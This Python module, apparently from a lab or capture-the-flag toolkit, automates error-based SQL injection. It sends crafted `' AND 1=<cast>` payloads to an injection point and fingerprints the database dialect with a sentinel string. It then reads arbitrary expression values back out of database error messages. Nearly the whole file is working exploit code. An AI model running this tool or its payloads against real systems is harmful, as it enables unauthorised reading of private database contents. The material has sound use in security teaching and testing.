from __future__ import annotations

import argparse
import re
import sys
from typing import Callable

from ..client import Target, base_parser
from .dialects import CANDIDATES, Dialect

# The lab oracle: send one raw payload at the injection point, return the body.
Inject = Callable[[str], str]
MakeInject = Callable[[Target], Inject]
Leak = Callable[[str], "str | None"]

SENTINEL = "ZZdetectZZ"


def arg_parser() -> argparse.ArgumentParser:
    return argparse.ArgumentParser(parents=[base_parser()])


def make_leak(inject: Inject, dialect: Dialect) -> Leak:
    pattern = re.compile(dialect.leak_re)

    def leak(expr: str) -> str | None:
        payload = f"' AND 1={dialect.error_cast.format(expr=expr)}{dialect.comment}"
        m = pattern.search(inject(payload))
        return m.group(1) if m else None
    return leak


def detect(inject: Inject) -> tuple[Dialect, Leak] | tuple[None, None]:
    for dialect in CANDIDATES:
        if dialect.error_cast is None or dialect.leak_re is None:
            continue
        leak = make_leak(inject, dialect)
        if leak(f"'{SENTINEL}'") == SENTINEL:
            return dialect, leak
    return None, None


def solve(target: Target, make_inject: MakeInject, expr: str) -> None:
    dialect, leak = detect(make_inject(target))
    if dialect is None:
        sys.exit("could not fingerprint a cast-error dialect; check injection point")
    print("dialect:", dialect.name)
    value = leak(expr)
    if value is None:
        sys.exit("no error message leaked; check injection point")
    print("recovered:", value)
